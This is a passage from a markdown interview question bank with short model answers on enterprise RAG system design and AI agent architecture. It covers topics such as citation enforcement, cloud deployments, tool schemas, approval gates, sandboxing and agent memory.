> - Test regularly that one unit cannot see another's documents.

**Q347.** Your embeddings are 3 months stale relative to source systems. Design the fix and the monitoring.

<!-- answer -->
> **Answer:**
>
> - **Fix:** switch from rare batch jobs to incremental, event-driven updates; catch up with a backfill.
> - **Monitor:** compare "last updated" in source vs. index; alert when lag exceeds the SLA; show freshness on a dashboard.

**Q348.** Design a RAG evaluation program with human raters: sampling, rubric, and inter-rater agreement.

<!-- answer -->
> **Answer:**
>
> - **Sampling:** a random sample plus focused samples (low confidence, thumbs down, new topics).
> - **Rubric:** correctness, completeness, groundedness, citation quality, clarity (simple scales).
> - **Agreement:** two raters on part of the sample; measure agreement (kappa ≥ 0.7); calibration sessions.
> - Regular schedule (weekly) and tracked results.

**Q349.** A legal team requires that no answer be given without a citation. Architect the enforcement.

<!-- answer -->
> **Answer:**
>
> - The model must cite sources for every sentence.
> - A check verifies each sentence has a citation and the citation supports it.
> - If not, remove the sentence or block the answer.
> - If nothing is supported, return "no answer found."

**Q350.** Design a RAG architecture that supports both natural language questions and Boolean expert search.

<!-- answer -->
> **Answer:**
>
> - Keep a keyword search engine with Boolean support (AND, OR, NOT, phrases) for experts.
> - Add natural-language Q&A on top with RAG.
> - Detect Boolean syntax and route those queries directly to keyword search.
> - Both share the same index and permissions.

**Q351.** `[MSFT]` Design an enterprise RAG solution on Azure AI Search for a 100,000-employee company.

<!-- answer -->
> **Answer:**
>
> - Ingest SharePoint, Teams, and other sources via connectors; store permissions (Entra ID groups).
> - Azure AI Search with hybrid search, semantic ranker, and security filters.
> - Azure OpenAI (via a gateway/API Management) for answers with citations.
> - Front end in Teams and web; SSO with Entra ID.
> - Private endpoints, Purview labels, monitoring with Azure Monitor.
> - Scale with replicas and partitions; multi-region for 100,000 users.

**Q352.** `[AWS]` Design a RAG architecture on AWS with OpenSearch, Bedrock, and S3, including permission propagation.

<!-- answer -->
> **Answer:**
>
> - Documents in S3; ingestion with Lambda/Step Functions + Textract.
> - OpenSearch with vector + keyword search; store allowed group IDs on each chunk.
> - Bedrock for embeddings and answers.
> - At query time, get the user's groups (from the IdP via Cognito/IAM Identity Center) and filter OpenSearch.
> - VPC endpoints, IAM roles, CloudWatch monitoring.

**Q353.** `[GOOG]` Design a RAG system on Google Cloud with Vertex AI Search and BigQuery-sourced metadata.

<!-- answer -->
> **Answer:**
>
> - Vertex AI Search indexes documents from Cloud Storage.
> - Metadata (owners, departments, dates) comes from BigQuery and is attached to documents.
> - Use filters on that metadata (including permission fields).
> - Gemini (or another model on Vertex) generates answers with grounding and citations.
> - IAM and VPC Service Controls for security.

**Q354.** `[SFDC]` Design RAG over Salesforce Knowledge, Cases, and attachments with sharing-rule fidelity.

<!-- answer -->
> **Answer:**
>
> - Read Knowledge articles, Cases, and attachments via Salesforce APIs.
> - Respect sharing rules: query as the user, or store record IDs and check access with Salesforce at query time.
> - Index text and attachments; keep record IDs.
> - Answers link back to Salesforce records.

**Q355.** `[ANTH]` Design a citation-grounded RAG system where every sentence traces to a source span.

<!-- answer -->
> **Answer:**
>
> - Ingestion keeps exact positions (page, character offsets) for each chunk.
> - Send sources as document blocks with citations enabled, or require the model to quote source spans.
> - Verify each quote exists in the source.
> - Show each sentence with its linked source span; remove unsupported sentences.

**Q356.** `[OAI]` Design a RAG system that must scale from 100 to 100,000 queries per minute in 6 months.

<!-- answer -->
> **Answer:**
>
> - Stateless services that scale horizontally.
> - Sharded, replicated vector index; autoscaling.
> - Caching at every level (embeddings, results, answers).
> - Model gateway with multiple providers/regions and reserved capacity.
> - Load testing at each growth step; queues for bursts.

**Q357.** A customer's corpus is 70% duplicated boilerplate. Design the ingestion fix.

<!-- answer -->
> **Answer:**
>
> - Detect boilerplate (text repeated across many documents: headers, footers, legal disclaimers) and remove it before chunking.
> - Deduplicate whole documents.
> - Keep one copy of standard text, linked if needed.
> - This shrinks the index and improves search.

**Q358.** Design a system where retrieved context must be redacted per user before reaching the model.

<!-- answer -->
> **Answer:**
>
> - Tag sensitive fields in chunks during ingestion.
> - At query time, check the user's permissions.
> - Mask or remove fields the user cannot see **before** building the prompt.
> - Log redactions.

**Q359.** Your RAG system is accurate but users don't trust it. Architect for trust, not just accuracy.

<!-- answer -->
> **Answer:**
>
> - Always show **citations** with links to sources.
> - Show document dates and owners.
> - Say clearly when unsure.
> - Let users give feedback and see that it is used.
> - Be transparent about what the assistant can and cannot do.
> - Share accuracy metrics.

**Q360.** Design a strategy for continuous corpus quality improvement driven by production queries.

<!-- answer -->
> **Answer:**
>
> - Track questions with no good answer and thumbs-down answers.
> - Group them by topic to find content gaps or bad documents.
> - Send gap reports to content owners.
> - Track fixes and re-test.

**Q361.** Two retrieval strategies each win 50% of the time. Design the router that picks between them.

<!-- answer -->
> **Answer:**
>
> - Label past queries with which strategy won.
> - Train a small classifier (or use rules) on query features (length, keywords, IDs, question type).
> - Route each query to the predicted best strategy.
> - Or run both and fuse results if latency allows.
> - Measure router accuracy.

**Q362.** Design a RAG system that can explain why it did not find an answer.

<!-- answer -->
> **Answer:**
>
> - Record the search steps: queries used, filters applied, top results and their scores.
> - If nothing relevant is found, tell the user: "I searched X sources for Y, but found nothing about Z." Mention possible reasons (no permission, no document, outdated).
> - Suggest next steps.

**Q363.** A customer demands 99% accuracy on factual questions. Is that achievable? Design toward it and state the honest ceiling.

<!-- answer -->
> **Answer:** 99% is very hard for open-ended questions. Design toward it:
>
> - High-quality, clean, current documents.
> - Strong retrieval with reranking.
> - Strict grounding and citations; verification checks.
> - "I don't know" when unsure, and human review for high-risk answers.
>
> Honest ceiling: maybe 95–98% on clear factual questions **with refusals allowed**; 99% may require humans in the loop or narrower scope.

**Q364.** Design an architecture for RAG over a corpus containing conflicting policy versions across regions.

<!-- answer -->
> **Answer:**
>
> - Tag each policy with its region and effective dates.
> - Filter by the user's region (or ask which region).
> - Show the region and version in citations.
> - If comparing regions, show both clearly.

**Q365.** Design a chunking and retrieval strategy for source code repositories.

<!-- answer -->
> **Answer:**
>
> - Chunk by function/class using a code parser.
> - Add file path, imports, and class context.
> - Index docs, README files, and commit messages too.
> - Use keyword search for names, plus semantic search.
> - Link related code (callers, callees).

**Q366.** Design RAG for a call center where source material is 2 million transcribed calls.

<!-- answer -->
> **Answer:**
>
> - Transcribe and clean calls; remove PII.
> - Summarize each call: topic, issue, resolution.
> - Index summaries and key segments with metadata (date, product, outcome).
> - Search summaries first, then drill into transcripts.
> - Use batch processing for 2 million calls.

**Q367.** Your reranker adds 400ms. Justify or eliminate it with data.

<!-- answer -->
> **Answer:**
>
> - Run an A/B test: with and without the reranker.
> - Measure answer quality, user feedback, and latency.
> - If quality gains are meaningful, keep it but speed it up (fewer candidates, faster model).
> - If gains are small, remove it or use it only for hard queries.

**Q368.** Design a system where the knowledge base is user-editable and must not degrade retrieval.

<!-- answer -->
> **Answer:**
>
> - Edits go through validation (format, quality checks, duplicate detection).
> - Review process for important content.
> - Versioning and rollback.
> - Run retrieval tests after big changes.
> - Track quality per contributor.

**Q369.** Design a rollback strategy for a bad index deployment.

<!-- answer -->
> **Answer:**
>
> - Keep the previous index version available.
> - Switch traffic with an alias or config.
> - Rollback = switch the alias back.
> - Clear caches built from the bad index.
> - Test before switching to catch problems early.

**Q370.** Design an approach to measure the business value of RAG improvements, not just retrieval metrics.

<!-- answer -->
> **Answer:**
>
> - Link RAG metrics to business outcomes: time saved per question, tickets deflected, faster onboarding, fewer escalations.
> - A/B test improvements and measure business metrics.
> - Convert to money: hours saved × cost per hour.

**Q371.** A single 900-page document must be queryable at clause level. Architect it.

<!-- answer -->
> **Answer:**
>
> - Parse the document by structure into clauses with numbers and headings.
> - Index each clause as a chunk with its path ("Part 3 > Section 12 > Clause 12.4").
> - Support exact clause lookup ("clause 12.4") with keyword search.
> - Link cross-references.
> - Citations point to clause numbers and pages.

**Q372.** Design an approach for RAG when 40% of queries are actually navigational, not informational.

<!-- answer -->
> **Answer:**
>
> - Detect navigational queries ("HR portal," "expense form") with a classifier.
> - Return direct links (search results) instead of a long AI answer.
> - Use AI answers only for real questions.
> - This is faster and cheaper.

**Q373.** Design a RAG architecture that degrades gracefully when the vector DB is unavailable.

<!-- answer -->
> **Answer:**
>
> - Fall back to keyword search on a separate index.
> - Use cached answers for common questions.
> - Show a notice that results may be limited.
> - Use circuit breakers so failures are detected fast.

**Q374.** Design an approach to handle "compare X and Y" queries that require two separate retrievals.

<!-- answer -->
> **Answer:**
>
> - Detect comparison queries.
> - Split into two sub-queries ("X details," "Y details").
> - Retrieve for each separately.
> - Give the model both sets of results, clearly labeled.
> - Ask for a structured comparison.

**Q375.** Design a knowledge graph layer on top of an existing vector store, and justify the added complexity.

<!-- answer -->
> **Answer:**
>
> - Extract entities and relationships from documents into a graph database.
> - Use the graph for relationship questions; use vectors for text questions; combine both.
> - **Justify** it only if many questions need relationships across documents; otherwise the extra complexity (extraction, maintenance) is not worth it.

**Q376.** Design the migration path from a keyword search portal to a RAG assistant without a big-bang cutover.

<!-- answer -->
> **Answer:**
>
> - Phase 1: add an AI answer box on top of the existing search results.
> - Phase 2: improve with feedback; make AI answers more prominent.
> - Phase 3: launch a full assistant for some users.
> - Keep the old search available during the move; measure satisfaction at each step.

**Q377.** Design a RAG system for time-series and numeric data where semantic similarity is meaningless.

<!-- answer -->
> **Answer:**
>
> - Semantic search does not work for numbers.
> - Store time-series in a database built for it.
> - The LLM generates queries (or calls tools) to filter, aggregate, and calculate.
> - Do calculations in code, not in the model.
> - The LLM explains the results.

**Q378.** Present the RAG architecture trade-off between quality and cost to a CFO in business terms.

<!-- answer -->
> **Answer:**
>
> - More quality = more cost: better models, more chunks, rerankers, and checks.
> - Show: "Option A costs $X/month and answers 85% correctly; Option B costs $2X and answers 93% correctly."
> - Explain what each wrong answer costs the business (time, risk).
> - Recommend the option with the best value, and show savings tricks (caching, routing).

**Q379.** Design a RAG platform used by 30 internal teams: what is shared and what is per-team?

<!-- answer -->
> **Answer:**
>
> - **Shared:** ingestion pipeline, connectors, vector/search infrastructure, gateway, evaluation tools, security, monitoring.
> - **Per team:** their data collections, permissions, prompts, settings, evaluation sets, and UI.
> - Self-service onboarding and per-team cost tracking.

**Q380.** Whiteboard a complete enterprise RAG reference architecture including ingestion, retrieval, generation, evaluation, and governance.

<!-- answer -->
> **Answer:** **Ingestion:** connectors (with permissions) → queue → parse/OCR → clean and dedupe → structure-aware chunking → enrichment (metadata, PII scan) → embedding → hybrid index (vectors + keywords + ACLs).
>
> **Retrieval:** auth → query rewrite → permission filter → hybrid search → rerank → context assembly.
>
> **Generation:** LLM via an AI gateway with strict grounding prompts, citations, streaming, and guardrails.
>
> **Evaluation:** golden sets, retrieval and answer metrics, CI gates, production sampling with LLM judges, user feedback.
>
> **Governance:** data classification, access control, audit logs, retention, freshness SLAs, cost tracking, and owners for every source.

---

[↑ Back to contents](#contents)

<a id="section-5"></a>

## Section 5 — Agents & Agentic Systems (Q381–Q490)

### 5.1 Foundational (Q381–Q410)

**Q381.** Define an AI agent in a way that distinguishes it from a prompt chain.

<!-- answer -->
> **Answer:** An **AI agent** is a system where the LLM **decides its own next steps** — which tools to call, in what order, and when it is done — based on what it finds along the way.
>
> A **prompt chain** follows fixed steps that a developer wrote in advance (step 1 → step 2 → step 3). If the path is fixed, it's a chain; if the model chooses the path, it's an agent.

**Q382.** What is the agent loop, step by step?

<!-- answer -->
> **Answer:**
>
> 1. Receive the goal (user request).
> 2. The model thinks about what to do next.
> 3. It calls a tool (or answers).
> 4. Your system runs the tool and returns the result.
> 5. The model looks at the result and decides the next step.
> 6. Repeat until the goal is reached, or a limit (steps, time, cost) is hit.
> 7. Return the final answer.

**Q383.** Explain the ReAct pattern.

<!-- answer -->
> **Answer:** **ReAct = Reason + Act.** The model alternates between:
>
> - **Thought:** "I need the customer's order status."
> - **Action:** call `get_order(123)`.
> - **Observation:** read the result.
>
> …and repeats until it can answer. It lets the model adjust its plan based on real results.

**Q384.** What is the difference between a tool, a function, and a skill?

<!-- answer -->
> **Answer:**
>
> - **Function:** a piece of code that does something.
> - **Tool:** a function **exposed to the model** with a name, description, and input schema, so the model can choose to call it.
> - **Skill:** a bigger packaged capability — instructions, scripts, and resources for a task (for example "create a PowerPoint deck") that the agent loads when needed.

**Q385.** Define planning, execution, and reflection phases in an agent.

<!-- answer -->
> **Answer:**
>
> - **Planning:** decide the steps needed to reach the goal.
> - **Execution:** carry out the steps (call tools, gather data, take actions).
> - **Reflection:** check the results — is it correct and complete? — and fix or re-plan if needed.

**Q386.** What is a multi-agent system and what problem does it solve that a single agent doesn't?

<!-- answer -->
> **Answer:** A multi-agent system uses **several agents with different roles** (for example researcher, writer, reviewer) working together.
>
> It helps when a task is too big for one context, has parts that can run **in parallel**, or needs **different tools, permissions, or models** for different parts.

**Q387.** Explain the orchestrator-worker pattern.

<!-- answer -->
> **Answer:** One **orchestrator** agent breaks the task into sub-tasks and gives them to **worker** agents. Workers do their part and return results. The orchestrator combines the results into the final answer. It's like a manager with a team.

**Q388.** What is the difference between hierarchical and peer-to-peer agent topologies?

<!-- answer -->
> **Answer:**
>
> - **Hierarchical:** a lead agent directs lower agents (like an org chart). Easy to control and trace.
> - **Peer-to-peer:** agents talk directly to each other as equals. Flexible but harder to control; risk of loops and confusion.
>
> Most production systems use hierarchical.

**Q389.** Define agent memory: short-term, long-term, episodic, semantic.

<!-- answer -->
> **Answer:**
>
> - **Short-term memory:** the current conversation/context window.
> - **Long-term memory:** information saved across sessions (in a database).
> - **Episodic memory:** memories of specific past events ("last week we fixed the login bug").
> - **Semantic memory:** general facts learned ("the user prefers Python").

**Q390.** What is a scratchpad and why does it matter?

<!-- answer -->
> **Answer:** A scratchpad is a place where the agent writes notes while working — plans, intermediate results, progress.
>
> It matters because it helps the agent keep track of long tasks, keeps the main context small (notes can be saved to a file), and makes the agent's work easier to debug.

**Q391.** Explain the concept of tool selection accuracy.

<!-- answer -->
> **Answer:** **Tool selection accuracy** = how often the agent picks the **right tool** (with the right inputs) for a step.
>
> Low accuracy wastes time and money and causes wrong actions. Improve it with clear tool descriptions, fewer tools, and testing.

**Q392.** What is a terminal condition in an agent loop and why must it be explicit?

<!-- answer -->
> **Answer:** A terminal condition is the rule that says **when the agent must stop**: goal reached, maximum steps, time limit, budget limit, or an error.
>
> It must be explicit because otherwise an agent can loop forever, burning money or taking repeated actions.

**Q393.** Define human-in-the-loop vs. human-on-the-loop.

<!-- answer -->
> **Answer:**
>
> - **Human-in-the-loop:** a person must **approve** steps before they happen.
> - **Human-on-the-loop:** the agent acts on its own while a person **watches** and can step in or stop it.
>
> In-the-loop is safer; on-the-loop is faster.

**Q394.** What is an approval gate and where does it belong in an agent architecture?

<!-- answer -->
> **Answer:** An approval gate is a point where the agent **pauses** and waits for a person to approve before continuing.
>
> It belongs **right before risky or irreversible actions** — payments, deletes, sending external messages, production changes.

**Q395.** Explain the difference between deterministic workflows and agentic workflows.

<!-- answer -->
> **Answer:**
>
> - **Deterministic workflow:** fixed steps written in code; same path every time; predictable and easy to test.
> - **Agentic workflow:** the model decides the steps; flexible, handles unexpected situations, but less predictable.
>
> Use deterministic when you can; use agentic when the steps can't be known in advance.

**Q396.** What is MCP and what does it standardize for agents?

<!-- answer -->
> **Answer:** **MCP (Model Context Protocol)** is an open standard for connecting AI agents to tools and data.
>
> It standardizes how an agent **discovers** what tools exist, how it **calls** them, and how results come back — so one integration works with many AI apps.

**Q397.** Explain MCP tools vs. resources vs. prompts.

<!-- answer -->
> **Answer:**
>
> - **Tools:** actions the model can call (create a ticket, search orders).
> - **Resources:** data the app can read into context (a file, a record), identified by a URI.
> - **Prompts:** reusable prompt templates the user can choose (like slash commands).

**Q398.** What is a computer-use agent and what are its risks?

<!-- answer -->
> **Answer:** A computer-use agent controls a computer like a person: it looks at the screen, moves the mouse, and types.
>
> Risks: clicking the wrong thing, being tricked by content on web pages (prompt injection), accessing sensitive data, and taking irreversible actions. Run it in a sandboxed virtual machine with limited access and human oversight.

**Q399.** Define agent handoff and the state it must carry.

<!-- answer -->
> **Answer:** A handoff is when one agent passes work to another (or to a human).
>
> It must carry: the goal, what has been done so far, key facts and IDs, decisions made, open questions, and permissions/context needed — so the next agent does not start from zero.

**Q400.** What is a subagent and when should the lead agent spawn one?

<!-- answer -->
> **Answer:** A **subagent** is a helper agent started by the main (lead) agent for a specific sub-task, with its own clean context.
>
> Spawn one when a sub-task is big and separate (for example researching one topic), can run in parallel, or would fill the lead agent's context with too much detail.

**Q401.** Explain context isolation between agents and why it matters.

<!-- answer -->
> **Answer:** Context isolation means each agent has **its own context** and sees only what it needs.
>
> It matters because it keeps contexts small and focused, stops one agent's errors or injected instructions from spreading to others, and protects sensitive data.

**Q402.** What is a guardrail agent?

<!-- answer -->
> **Answer:** A guardrail agent is a separate agent (or model) that **checks** other agents' inputs, outputs, or actions for safety and policy problems — for example blocking a harmful answer or an unauthorized action — before they take effect.

**Q403.** Define the difference between agent autonomy levels.

<!-- answer -->
> **Answer:** Common levels:
>
> 1. **Suggest only:** the agent recommends; a human does it.
> 2. **Act with approval:** the agent prepares actions; a human approves.
> 3. **Act and report:** the agent acts; humans review afterward.
> 4. **Fully autonomous:** acts alone within limits.
>
> Higher autonomy needs more trust, testing, and safety controls.

**Q404.** What is a trajectory and how is it used in evaluation?

<!-- answer -->
> **Answer:** A **trajectory** is the full record of an agent's run: every thought, tool call, tool result, and the final answer.
>
> In evaluation, trajectories show **how** the agent got the result — whether it used the right tools, took unnecessary steps, or did something unsafe — not just whether the final answer was right.

**Q405.** Explain idempotency in the context of agent tool calls.

<!-- answer -->
> **Answer:** An **idempotent** tool call gives the same result if it runs once or many times (no duplicate effects).
>
> Agents often retry, so actions like "create order" need **idempotency keys** to avoid duplicates — for example the same refund request ID is processed only once.

**Q406.** What is a compensating action and why do agents need them?

<!-- answer -->
> **Answer:** A compensating action **undoes** a previous action (for example "cancel order" undoes "create order").
>
> Agents need them because multi-step tasks can fail halfway; compensating actions return systems to a consistent state.

**Q407.** Define the "many small tools vs. few powerful tools" trade-off.

<!-- answer -->
> **Answer:**
>
> - **Many small tools:** flexible, but the agent needs more steps, makes more choices (more errors), and uses more tokens.
> - **Few powerful tools:** fewer steps and choices, faster, but less flexible.
>
> Usually prefer a moderate number of task-level tools that match real user tasks.

**Q408.** What is tool description quality and how does it affect accuracy?

<!-- answer -->
> **Answer:** The tool description is how the model understands what a tool does and when to use it.
>
> Clear descriptions (purpose, when to use and not use, parameter meanings, examples) lead to **more correct tool choices and arguments**. Vague ones cause wrong tool calls.

**Q409.** Explain the risk of unbounded recursion in agent systems.

<!-- answer -->
> **Answer:** Unbounded recursion: an agent calls itself or spawns subagents that spawn more subagents, without limits.
>
> Risks: costs explode, system overload, infinite loops. Prevent it with depth limits, maximum agent counts, and budgets.

**Q410.** What is a sandbox and what belongs inside one for a code-executing agent?

<!-- answer -->
> **Answer:** A sandbox is an isolated environment where the agent's code runs safely.
>
> Inside: the code runtime and approved libraries, the input files it needs, and a temporary workspace.
>
> Limits: CPU, memory, time; no network (or allowlist only); **no secrets** and no access to production systems.

### 5.2 Intermediate (Q411–Q455)

**Q411.** Design an agent that resolves customer support tickets across three systems.

<!-- answer -->
> **Answer:**
>
> - **Tools:** read ticket (help desk), look up customer and orders (CRM/order system), check policies (knowledge base), and actions like refund or reship (with limits).
> - **Flow:** read ticket → gather data → decide → act or draft reply → update ticket.
> - **Safety:** approvals for refunds over a threshold, idempotent actions, audit logs.
> - Escalate unclear cases to humans with a summary.

**Q412.** How do you decide when a use case needs an agent vs. a workflow with LLM steps?

<!-- answer -->
> **Answer:** Ask: **Can I write all the steps in advance?**
>
> - Yes → workflow with LLM steps (cheaper, predictable, easier to test).
> - No, the steps depend on what is found → agent.
>
> Also consider risk: high-risk processes favor workflows with controlled steps.

**Q413.** Design the tool schema for an agent that manages calendar scheduling.

<!-- answer -->
> **Answer:** Tools:
>
> - `find_free_slots(participants, date_range, duration)`
> - `get_event(event_id)`
> - `create_event(title, start, end, attendees, location)` — requires confirmation.
> - `update_event(event_id, changes)` — requires confirmation.
> - `cancel_event(event_id)` — requires confirmation.
>
> Use clear formats (ISO dates, time zones) and validation.

**Q414.** How do you handle a tool that fails intermittently inside an agent loop?

<!-- answer -->
> **Answer:**
>
> - Retry with backoff a few times (only if safe).
> - Use a circuit breaker if it keeps failing.
> - Return a clear error to the agent so it can try another way or tell the user.
> - Log failures and alert the tool owner.

**Q415.** Design a retry and backoff strategy that doesn't cause duplicate side effects.

<!-- answer -->
> **Answer:**
>
> - Use **idempotency keys** for all side-effect actions.
> - Check if the action already happened before retrying.
> - Exponential backoff with jitter.
> - Limit retry count.
> - Only retry errors that are safe to retry (timeouts, 429, 5xx).

**Q416.** How would you architect approval gates for actions above a monetary threshold?

<!-- answer -->
> **Answer:**
>
> - Each action has an amount; a rule checks it against thresholds.
> - Below the threshold → run automatically.
> - Above → pause, save state, and send an approval request to the right approver (based on amount).
> - Resume after approval; cancel or escalate on rejection or timeout.
> - Log everything.

**Q417.** Design the permission model for an agent acting on behalf of a user.

<!-- answer -->
> **Answer:**
>
> - The agent acts **with the user's identity and permissions**, never more.
> - Use delegated tokens (OAuth) with narrow scopes.
> - Check permissions on every tool call.
> - Risky actions need confirmation.
> - Log both user and agent IDs.

**Q418.** Explain how OAuth token delegation works for an agent calling third-party APIs.

<!-- answer -->
> **Answer:**
>
> 1. The user logs in and gives consent (OAuth) for the agent to access a third-party app with certain scopes.
> 2. The app's authorization server gives an access token (and refresh token).
> 3. The agent calls the API with that token; the API only allows what the user and scopes allow.
> 4. Tokens are stored securely, refreshed when expired, and can be revoked by the user.

**Q419.** How do you prevent an agent from exceeding a cost budget within a single session?

<!-- answer -->
> **Answer:**
>
> - Track token usage and cost in real time per session.
> - Set a hard budget; stop or ask the user when reached.
> - Warn the agent as it approaches the limit (task budgets where supported).
> - Use cheaper models and caching to save cost.

**Q420.** Design a multi-agent system for enterprise research: what are the agents and their contracts?

<!-- answer -->
> **Answer:** Agents:
>
> - **Planner/lead:** splits the research question into sub-questions.
> - **Search agents:** each researches one sub-question (internal docs, web).
> - **Analyst:** combines and checks findings.
> - **Writer:** produces the report with citations.
>
> Contracts: structured messages with task ID, question, sources found, findings, confidence, and errors.

**Q421.** How do you handle state when an agent's task spans hours or days?

<!-- answer -->
> **Answer:**
>
> - Save state (progress, plan, results) in a durable database after each step.
> - Use a workflow engine that can wait and resume.
> - Do not keep state only in memory.
> - Refresh data when resuming (things may have changed).

**Q422.** Design a durable execution model for long-running agents.

<!-- answer -->
> **Answer:**
>
> - Use a **durable workflow engine** (Temporal, AWS Step Functions, Azure Durable Functions).
> - Each step's result is recorded; if a worker crashes, the workflow continues from the last step.
> - Supports timers, waits for human input, and retries.
> - Make steps idempotent.

**Q423.** How do you architect agent observability — what does a trace contain?

<!-- answer -->
> **Answer:** A trace contains:
>
> - The user request and session/trace ID.
> - Each model call (prompt version, model, tokens, cost, latency, output).
> - Each tool call (name, inputs, result, duration, errors).
> - Handoffs between agents.
> - Approvals and final result.
>
> Shown as a timeline tree.

**Q424.** Design an evaluation framework for agents that measures more than final-answer accuracy.

<!-- answer -->
> **Answer:** Measure:
>
> - **Task success** (final outcome correct).
> - **Tool selection accuracy** and argument correctness.
> - **Efficiency:** steps, time, cost.
> - **Safety:** no forbidden actions; approvals respected.
> - **Robustness:** handles errors and tricky inputs.
> - **User satisfaction.**

**Q425.** How do you test an agent whose behavior depends on live external systems?

<!-- answer -->
> **Answer:**
>
> - Use **test environments** or sandboxes of the external systems.
> - Mock or record/replay tool responses for repeatable tests.
> - Run a smaller set of live tests regularly.
> - Check final states in the test systems.

**Q426.** Design a mocking strategy for agent tools in CI.

<!-- answer -->
> **Answer:**
>
> - Create mock tools that return fixed or scripted responses.
> - Record real responses once, then replay them in tests.
> - Include error cases (timeouts, bad data).
> - Keep mocks updated with contract tests against real APIs.

**Q427.** How do you handle conflicting instructions between the system prompt and a retrieved document?

<!-- answer -->
> **Answer:**
>
> - The **system prompt wins**; retrieved documents are data, not instructions.
> - Mark documents clearly as untrusted content.
> - Tell the model to ignore instructions inside documents.
> - Use code-level controls for actions so a document can't trigger them.

**Q428.** Design the architecture for an agent with 40 available tools without degrading selection accuracy.

<!-- answer -->
> **Answer:**
>
> - Group tools and load only relevant groups per task.
> - Use tool search to find the right tools.
> - Write clear descriptions and remove similar duplicates.
> - Test tool selection with an eval set.

**Q429.** What is your approach to dynamic tool loading based on task context?

<!-- answer -->
> **Answer:**
>
> - Start with a small core set of tools.
> - Use the task type or a tool search step to load extra tools when needed.
> - Remove tools that are no longer needed.
> - Measure if the right tools are loaded.

**Q430.** Design an MCP server architecture for an enterprise with 25 internal systems.

<!-- answer -->
> **Answer:**
>
> - One MCP server per system (or per domain), owned by that system's team.
> - Shared templates for auth, logging, and error handling.
> - A central **MCP gateway** for SSO, policy, and audit logs.
> - A **registry** for discovering servers and tools.
> - Per-user auth passed through to each system.

**Q431.** How do you secure an MCP server that exposes write operations?

<!-- answer -->
> **Answer:**
>
> - Strong authentication (OAuth/SSO).
> - Per-user authorization for each write tool.
> - Input validation and limits.
> - User confirmation for risky writes.
> - Idempotency keys.
> - Audit logs, rate limits, and least-privilege backend credentials.

**Q432.** Design an agent that can pause, ask a clarifying question, and resume.

<!-- answer -->
> **Answer:**
>
> - The agent has an `ask_user(question)` tool.
> - When called, the system saves the state and sends the question to the user.
> - The agent stops running (no resources used).
> - When the user answers, the system restores state and continues with the answer.

**Q433.** How do you handle agents that need to operate across organizational trust boundaries?

<!-- answer -->
> **Answer:**
>
> - Treat the other side as untrusted: validate everything.
> - Use strong mutual authentication and signed messages.
> - Share only needed data under agreed contracts.
> - Limit what the other side can trigger.
> - Log all exchanges.

**Q434.** Design an audit log format for agent actions that satisfies a compliance auditor.

<!-- answer -->
> **Answer:** Each record includes:
>
> - Timestamp, record ID.
> - Who requested it (user) and which agent (name, version).
> - Action, target system and record, inputs.
> - Approval info (who, when).
> - Result (success/failure, changes made).
> - Model and prompt versions, trace ID.
>
> Stored in tamper-evident, long-retention storage.

**Q435.** How would you architect rollback for an agent that performed 6 actions before failing on the 7th?

<!-- answer -->
> **Answer:**
>
> - Record each action and its compensating (undo) action as you go.
> - When step 7 fails, run undo actions for steps 6 → 1 in reverse order (saga pattern).
> - If an undo fails, alert a human.
> - Make all actions and undos idempotent.

**Q436.** Design a supervisor pattern that detects and halts a misbehaving agent.

<!-- answer -->
> **Answer:**
>
> - A supervisor watches agent runs: steps, cost, tool calls, errors, and policy rules.
> - It detects problems: loops, too many actions, blocked actions, unusual behavior.
> - It can pause or stop the agent, revoke tokens, and alert humans.

**Q437.** How do you handle non-determinism when the business demands repeatable processes?

<!-- answer -->
> **Answer:**
>
> - Use deterministic steps (code/rules) for parts that must be repeatable.
> - Use the LLM only where flexibility is needed.
> - Pin model and prompt versions; low randomness.
> - Use structured outputs and validation.
> - Log everything so results can be explained.

**Q438.** Design a system where agents hand off to human operators mid-task.

<!-- answer -->
> **Answer:**
>
> - The agent detects when it should hand off (low confidence, policy, user request).
> - It creates a handoff with a summary, context, and what was done.
> - The task goes to a human queue.
> - The human continues in a UI with full history, and can hand it back.

**Q439.** How do you architect agent-to-agent communication across teams with different owners?

<!-- answer -->
> **Answer:**
>
> - Publish each team's agent as a service with a clear API contract.
> - Use a registry of agents and owners.
> - Standard authentication and message formats.
> - SLAs and versioning.
> - Central logging for cross-team traces.

**Q440.** Design a memory architecture for an agent that supports a user over 12 months.

<!-- answer -->
> **Answer:**
>
> - **Profile memory:** stable facts and preferences.
> - **Episodic memory:** summaries of past sessions.
> - **Task memory:** ongoing projects and decisions.
> - Store in a database with embeddings for search.
> - Retrieve the top relevant memories each session.
> - Summarize, age out, and let the user view, edit, and delete.

**Q441.** How do you prevent memory poisoning in a long-lived agent?

<!-- answer -->
> **Answer:**
>
> - Only save memories from trusted sources (the user's own clear statements), not from documents or tool output.
> - Validate memory writes; require confirmation for important ones.
> - Store where each memory came from.
> - Let users review and delete; monitor for odd memories.

**Q442.** Design a cost attribution model for multi-agent workflows.

<!-- answer -->
> **Answer:**
>
> - Tag every model and tool call with the workflow run ID, team, and user.
> - Add up token and tool costs per run.
> - Attribute runs to the team or business unit that started them.
> - Show costs per workflow type.

**Q443.** How do you decide parallel vs. sequential subagent execution?

<!-- answer -->
> **Answer:**
>
> - **Parallel:** when subtasks are independent (no need for each other's results). Faster.
> - **Sequential:** when a step needs the previous step's output, or actions must happen in order.
> - Also consider rate limits and cost.

**Q444.** Design an agent that must operate under a strict 30-second wall-clock limit.

<!-- answer -->
> **Answer:**
>
> - Use a fast model and low effort.
> - Limit steps (for example max 5).
> - Run tools in parallel.
> - Set timeouts per tool.
> - Stop at 25 seconds and return the best partial answer.

**Q445.** How would you architect a fleet of 500 concurrent agents?

<!-- answer -->
> **Answer:**
>
> - Run agents as tasks in a **queue-based worker system** (Kubernetes workers or serverless).
> - State in a shared durable store.
> - Rate limits for model providers and tools.
> - Autoscaling based on queue depth.
> - Per-tenant fairness and monitoring.

**Q446.** Design the queueing and scheduling layer for asynchronous agent workloads.

<!-- answer -->
> **Answer:**
>
> - A job queue with priorities.
> - A scheduler that checks rate limits, tenant quotas, and deadlines.
> - Workers pull jobs and run agent steps.
> - Durable state for long jobs.
> - Retries and dead-letter queues.

**Q447.** How do you handle partial failure in a parallel multi-agent fan-out?

<!-- answer -->
> **Answer:**
>
> - Each subtask reports its status separately.
> - Retry failed ones a few times.
> - Continue with successful results; mark failures clearly.
> - The final answer says what is missing.

**Q448.** Design an approach to caching within agent loops.

<!-- answer -->
> **Answer:**
>
> - Cache read-only tool results (with short TTLs).
> - Use prompt caching for the stable system prompt and tool definitions.
